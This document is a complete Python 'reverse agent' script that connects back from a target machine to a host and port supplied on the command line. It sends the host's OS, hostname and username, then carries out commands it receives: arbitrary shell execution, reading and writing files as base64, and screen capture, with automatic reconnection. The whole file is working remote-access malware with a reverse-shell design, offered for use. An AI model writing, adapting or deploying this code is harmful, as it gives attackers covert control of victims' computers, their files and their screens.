#!/usr/bin/env python3
# agent.py — reverse agent. Run on target: python3 agent.py <host> <port>
# On Windows: py -3 agent.py <host> <port>

import socket, struct, json, sys, os, platform, getpass, subprocess, base64, time

def send_frame(sock, obj):
    data = json.dumps(obj).encode()
    sock.sendall(struct.pack(">I", len(data)) + data)

def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf

def recv_frame(sock):
    hdr = recv_exact(sock, 4)
    if not hdr: return None
    (ln,) = struct.unpack(">I", hdr)
    body = recv_exact(sock, ln)
    return json.loads(body.decode()) if body else None

def info():
    return {
        "os": platform.system(),
        "release": platform.release(),
        "host": platform.node(),
        "user": getpass.getuser(),
        "arch": platform.machine(),
        "py": platform.python_version(),
    }

def run_shell(cmd):
    try:
        if platform.system() == "Windows":
            p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
        else:
            p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
        return {"ok": True, "out": p.stdout, "err": p.stderr}
    except Exception as e:
        return {"ok": False, "err": str(e)}

def handle(sock, msg):
    op = msg.get("op")
    if op == "ping":
        return {"ok": True}
    if op == "shell":
        return run_shell(msg.get("cmd", ""))
    if op == "read":
        try:
            data = open(msg["path"], "rb").read()
            return {"ok": True, "data": base64.b64encode(data).decode()}
        except Exception as e:
            return {"ok": False, "err": str(e)}
    if op == "write":
        try:
            open(msg["path"], "wb").write(base64.b64decode(msg["data"]))
            return {"ok": True}
        except Exception as e:
            return {"ok": False, "err": str(e)}
    if op == "screenshot":
        try:
            from PIL import ImageGrab
            import io
            im = ImageGrab.grab()
            buf = io.BytesIO(); im.save(buf, format="PNG")
            return {"ok": True, "data": base64.b64encode(buf.getvalue()).decode()}
        except Exception as e:
            return {"ok": False, "err": f"pillow/screen: {e}"}
    return {"ok": False, "err": f"unknown op {op}"}

def main():
    if len(sys.argv) < 3:
        print("usage: agent.py <host> <port>"); return
    host, port = sys.argv[1], int(sys.argv[2])
    while True:
        try:
            s = socket.create_connection((host, port), timeout=15)
            send_frame(s, {"op": "hello", "info": info()})
            while True:
                msg = recv_frame(s)
                if msg is None:
                    break
                if msg.get("op") == "ping":
                    send_frame(s, {"ok": True})
                    continue
                send_frame(s, handle(s, msg))
        except Exception:
            time.sleep(3)

if __name__ == "__main__":
    main()